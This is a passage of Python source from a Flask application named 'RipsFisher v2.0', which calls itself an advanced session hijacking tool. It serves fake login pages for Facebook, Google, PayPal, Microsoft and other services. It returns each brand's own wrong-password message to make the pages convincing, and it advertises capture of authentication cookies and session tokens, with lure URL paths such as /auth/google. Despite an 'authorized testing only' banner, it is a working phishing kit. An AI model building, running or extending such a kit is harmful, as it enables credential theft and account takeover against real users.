            return "The password you entered is incorrect. Please try again.", 401
        elif 'instagram' in referrer:
            return "Sorry, your password was incorrect. Please double-check your password.", 401
        elif 'twitter' in referrer or 'x.com' in referrer:
            return "The email and password you entered did not match our records. Please try again.", 401
        elif 'linkedin' in referrer:
            return "Please enter a valid username and password.", 401
        elif 'microsoft' in referrer:
            return "Your account or password is incorrect.", 401
        elif 'netflix' in referrer:
            return "Incorrect password. Please try again or you can reset your password.", 401
        elif 'paypal' in referrer:
            return "The email or password you entered is incorrect. Please try again.", 401
        elif 'github' in referrer:
            return "Incorrect username or password.", 401
        elif 'tiktok' in referrer:
            return "The username or password you entered is incorrect. Please try again.", 401
        else:
            return "Login failed. Please check your credentials and try again.", 401

    def update_server_config(self, host, port, domain):
        """Update server configuration"""
        self.config['server']['host'] = host
        self.config['server']['port'] = port
        self.config['server']['domain'] = domain
        self.save_config()
        print(f"✅ Updated server config: {host}:{port} ({domain})")

    def run(self, host=None, port=None, domain=None):
        """Run the application with custom VPS/domain settings"""
        self.start_time = datetime.now()
        host = host or self.config['server']['host']
        port = port or self.config['server']['port']
        domain = domain or self.config['server']['domain']
        
        # Update config if custom values provided
        if host != self.config['server']['host'] or port != self.config['server']['port']:
            self.update_server_config(host, port, domain)
        
        print(f"""
        ╔═══════════════════════════════════════════════╗
        ║              RipsFisher v2.0                 ║
        ║    Advanced Session Hijacking Tool           ║
        ║                                               ║
        ║  🔒 FOR AUTHORIZED TESTING ONLY              ║
        ║  🌐 Domain: {domain: <30} ║
        ║  📡 Host: {host: <15} Port: {port: <5}       ║
        ║  🔗 Dashboard: http://{host}:{port}          ║
        ║  👑 Admin: http://{host}:{port}/admin        ║
        ║  ⚠️  Legal and ethical use required          ║
        ╚═══════════════════════════════════════════════╝
        
        Default Admin Password: admin123
        Change this immediately in production!
        
        🎭 ADVANCED SESSION HIJACKING FEATURES:
        ✅ Real Authentication Cookies Capture
        ✅ Session Hijacking with Token Capture  
        ✅ Advanced Cookie Processing
        ✅ Session Hijackability Assessment
        ✅ Real-time Session Monitoring
        
        🔐 CAPTURE METHODS IMPLEMENTED:
        • Client-side cookie extraction
        • Server-side cookie processing
        • Session token interception
        • Auth token capture
        • Real auth cookies post-login
        • Comprehensive session hijacking
        
        📋 AVAILABLE TEMPLATES:
        • Facebook, Google, LinkedIn, Twitter
        • GitHub, Instagram, Netflix, PayPal
        • Microsoft, TikTok
        
        🔗 CLEAN URL PATHS:
        • /login/tiktok
        • /auth/google  
        • /signin/facebook
        • /account/linkedin
        • /secure/microsoft
        """)
        
        self.socketio.run(self.app, host=host, port=port, debug=False)

# Create and run application
if __name__ == '__main__':
    app = RipsFisher()
    app.run()
